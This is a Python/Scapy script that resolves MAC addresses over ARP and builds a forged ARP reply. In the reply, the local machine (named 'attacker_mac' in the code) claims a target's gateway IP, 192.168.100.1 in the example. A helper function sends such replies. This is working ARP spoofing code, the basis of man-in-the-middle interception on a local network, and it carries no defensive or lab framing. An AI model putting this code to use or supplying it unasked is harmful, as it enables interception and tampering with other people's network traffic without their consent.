from scapy.all import conf, get_if_addr, get_if_hwaddr, Ether, ARP, srp, sendp


def resolve_mac(target_ip, interface=None):
    """
    Resolve a host's MAC address using an ARP request.

    Args:
        target_ip: IPv4 address of the target host.
        interface: Network interface to use, or Scapy's default.

    Returns:
        The responding host's MAC address, or None if no reply is received.
    """
    if interface is None:
        interface = conf.iface

    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target_ip)

    answered, _ = srp(
        packet,
        iface=interface,
        timeout=2,
        verbose=False
    )

    if answered:
        return answered[0][1][ARP].hwsrc

    return None

def get_interface_info(interface=None):
    if interface is None:
        interface = conf.iface

    return {
        "interface": str(interface),
        "ip": get_if_addr(interface),
        "mac": get_if_hwaddr(interface),
    }

def build_arp_reply(claimed_ip, target_ip, interface=None, advertised_mac=None):
    """
    Construct an ARP reply associating claimed_ip with
    the specified MAC address, or the local interface's MAC by default.

    Resolves the target's MAC automatically.

    Returns:
        A Scapy Ether/ARP packet without transmitting it.
    """
    if interface is None:
        interface = conf.iface

    target_mac = resolve_mac(target_ip, interface)

    if target_mac is None:
        raise ValueError(f"Could not resolve MAC for {target_ip}")

    attacker_mac = get_if_hwaddr(interface)
    sender_mac = advertised_mac or attacker_mac

    packet = (
        Ether(src=attacker_mac, dst=target_mac)
        / ARP(
            op=2,
            psrc=claimed_ip,
            hwsrc=sender_mac,
            pdst=target_ip,
            hwdst=target_mac,
        )
    )

    return packet

def send_arp_reply(packet, interface):
    """
    Transmit a single constructed ARP reply
    over the specified network interface.
    """
    sendp(packet, iface=interface, count=1, verbose=False)

if __name__ == "__main__":
    print(get_interface_info())
    print("Router MAC:", resolve_mac("192.168.100.1"))

    packet = build_arp_reply(claimed_ip="192.168.100.1", target_ip="192.168.100.10",)
    packet.show()
